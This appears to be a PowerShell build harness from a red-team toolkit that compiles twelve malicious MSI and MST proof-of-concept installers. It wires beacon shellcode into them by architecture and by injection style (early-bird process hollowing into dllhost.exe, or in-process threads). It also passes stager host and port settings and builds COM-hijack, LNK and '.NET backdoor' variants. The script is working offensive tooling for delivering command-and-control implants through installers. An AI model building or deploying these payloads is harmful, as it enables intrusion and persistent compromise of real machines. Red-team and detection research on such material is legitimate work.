param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [string]$Arch = "auto",
    [string]$InstallDir,
    [string]$StagerHost,
    [int]$StagerPort
)

$ErrorActionPreference = "Stop"
$baseDir = Split-Path -Parent $PSScriptRoot

# Earlybird POCs need xthread shellcode; createthread POCs need xprocess.
# Auto-derive variants from -Shellcode path (e.g. http8080_x64.xprocess.bin):
#   x86:     s/x64/x86/
#   xthread: s/xprocess/xthread/
$scX64xp = $Shellcode
$scX86xp = if ($Shellcode) { $Shellcode -replace '_x64\.', '_x86.' } else { $null }
$scX64xt = if ($Shellcode) { $Shellcode -replace '\.xprocess\.', '.xthread.' } else { $null }
$scX86xt = if ($Shellcode) { ($Shellcode -replace '_x64\.', '_x86.') -replace '\.xprocess\.', '.xthread.' } else { $null }

if ($Shellcode) {
    foreach ($p in @($scX86xp, $scX64xt, $scX86xt)) {
        if ($p -and -not (Test-Path $p)) {
            Write-Warning "Derived shellcode not found: $p"
        }
    }
}

# Earlybird POCs use process-hollowing injection (need xthread so beacon lives in injected process)
# Createthread POCs run shellcode in-process (xprocess spawns child that survives)
# Earlybird: beacon injected into separate dllhost.exe (needs xthread)
# .NET CA POCs use createthread instead (earlybird fails from Session 0)
# but still need xthread since the host rundll32 dies after CA returns
$earlybirdPocs = @("1-exe", "2-jscript")
$xthreadPocs = @("1-exe", "2-jscript", "4-dotnet", "7-dotnet-backdoor")

$pocs = @(
    @{ Type = "MSI"; Name = "1-exe" }
    @{ Type = "MSI"; Name = "2-jscript" }
    @{ Type = "MSI"; Name = "3-post-actions" }
    @{ Type = "MSI"; Name = "4-dotnet" }
    @{ Type = "MSI"; Name = "5-lnk" }
    @{ Type = "MSI"; Name = "6-com-hijack" }
    @{ Type = "MSI"; Name = "7-dotnet-backdoor" }
    @{ Type = "MST"; Name = "1-exe" }
    @{ Type = "MST"; Name = "2-jscript" }
    @{ Type = "MST"; Name = "3-post-actions" }
    @{ Type = "MST"; Name = "4-dotnet" }
    @{ Type = "MST"; Name = "5-lnk" }
)

$pass = 0
$fail = 0
$results = @()

foreach ($poc in $pocs) {
    $label = "$($poc.Type) $($poc.Name)"
    $subfolder = if ($poc.Type -eq "MSI") { "msi" } else { "mst" }
    $script = Join-Path $baseDir "pocs\$subfolder\$($poc.Name)\build.ps1"

    Write-Host "`n========================================" -ForegroundColor White
    Write-Host "  $label" -ForegroundColor Cyan
    Write-Host "========================================" -ForegroundColor White

    $buildArgs = @{}

    if ($poc.Name -ne "6-com-hijack" -and $Shellcode) {
        $needsXthread = $poc.Name -in $xthreadPocs
        $isX86 = $poc.Name -eq "2-jscript"
        if ($isX86 -and $needsXthread) { $buildArgs["Shellcode"] = $scX86xt }
        elseif ($isX86)                { $buildArgs["Shellcode"] = $scX86xp }
        elseif ($needsXthread)         { $buildArgs["Shellcode"] = $scX64xt }
        else                           { $buildArgs["Shellcode"] = $scX64xp }
    }

    if ($poc.Type -eq "MST" -or $poc.Name -eq "7-dotnet-backdoor") {
        if ($TargetMsi) { $buildArgs["TargetMsi"] = $TargetMsi }
    }

    if ($Arch -ne "auto") {
        $buildArgs["Arch"] = $Arch
    }

    if ($InstallDir -and $poc.Name -ne "7-dotnet-backdoor" -and $poc.Type -eq "MSI" -and $poc.Name -ne "6-com-hijack") {
        $buildArgs["InstallDir"] = $InstallDir
    }

    if ($StagerHost -and $poc.Name -in @("3-post-actions", "5-lnk")) {
        $buildArgs["StagerHost"] = $StagerHost
    }

    if ($StagerPort -and $poc.Name -in @("3-post-actions", "5-lnk")) {
        $buildArgs["StagerPort"] = $StagerPort
    }

    try {
        $global:LASTEXITCODE = 0
        & $script @buildArgs
        $buildDir = Join-Path (Split-Path $script) "build"
        if (-not (Test-Path $buildDir) -or (Get-ChildItem $buildDir -File).Count -eq 0) {
            throw "build directory empty or missing"
        }
        Write-Host "[+] $label - OK" -ForegroundColor Green
        $results += @{ Label = $label; Status = "OK" }
        $pass++
    } catch {
        Write-Host "[X] $label - FAILED: $_" -ForegroundColor Red
        $results += @{ Label = $label; Status = "FAIL"; Error = "$_" }
        $fail++
    }
}

Write-Host "`n========================================" -ForegroundColor White
Write-Host "  BUILD SUMMARY: $pass OK, $fail failed" -ForegroundColor $(if ($fail -eq 0) { "Green" } else { "Yellow" })
Write-Host "========================================" -ForegroundColor White

foreach ($r in $results) {
    $color = if ($r.Status -eq "OK") { "Green" } else { "Red" }
    $line = "  [{0}] {1}" -f $r.Status, $r.Label
    if ($r.Error) { $line += " - $($r.Error)" }
    Write-Host $line -ForegroundColor $color
}

if ($fail -gt 0) { exit 1 }
